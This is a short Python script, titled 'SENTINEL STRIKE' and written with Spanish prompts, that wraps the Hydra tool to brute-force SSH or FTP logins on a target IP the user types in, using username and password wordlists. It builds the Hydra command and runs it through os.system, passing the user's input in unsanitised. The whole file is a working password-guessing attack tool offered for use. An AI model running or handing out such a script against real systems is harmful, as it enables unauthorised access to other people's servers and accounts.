#!/usr/bin/env python3
import os
import sys
import time
import subprocess

R = '\033[31m'
G = '\033[32m'
C = '\033[36m'
W = '\033[0m'

def banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{R}>>> SENTINEL STRIKE v1.0 | RED TEAM AUTOMATION <<<{W}")

def lanzar_ataque():
    banner()
    print(f"\n{C}[INFO] Este script requiere Hydra instalado.{W}")
    target = input(f"{R}Target IP: {W}")
    
    # Detección simple de archivos locales
    u_file = input("Nombre archivo Usuarios (ej: user.txt): ")
    p_file = input("Nombre archivo Passwords (ej: pass.txt): ")
    
    print("\n1. SSH (Default Port 22)")
    print("2. SSH Custom Port (Docker 2222)")
    print("3. FTP")
    opc = input(f"\n{R}Opción: {W}")
    
    port = "22"
    service = "ssh"
    
    if opc == "2":
        port = "2222"
    elif opc == "3":
        service = "ftp"
        port = "21"
        
    cmd = f"hydra -L {u_file} -P {p_file} -s {port} -t 4 -I -V {service}://{target}"
    
    print(f"\n{C}Comando: {cmd}{W}")
    if input("¿Ejecutar? (s/n): ") == "s":
        os.system(cmd)

if __name__ == "__main__":
    lanzar_ataque()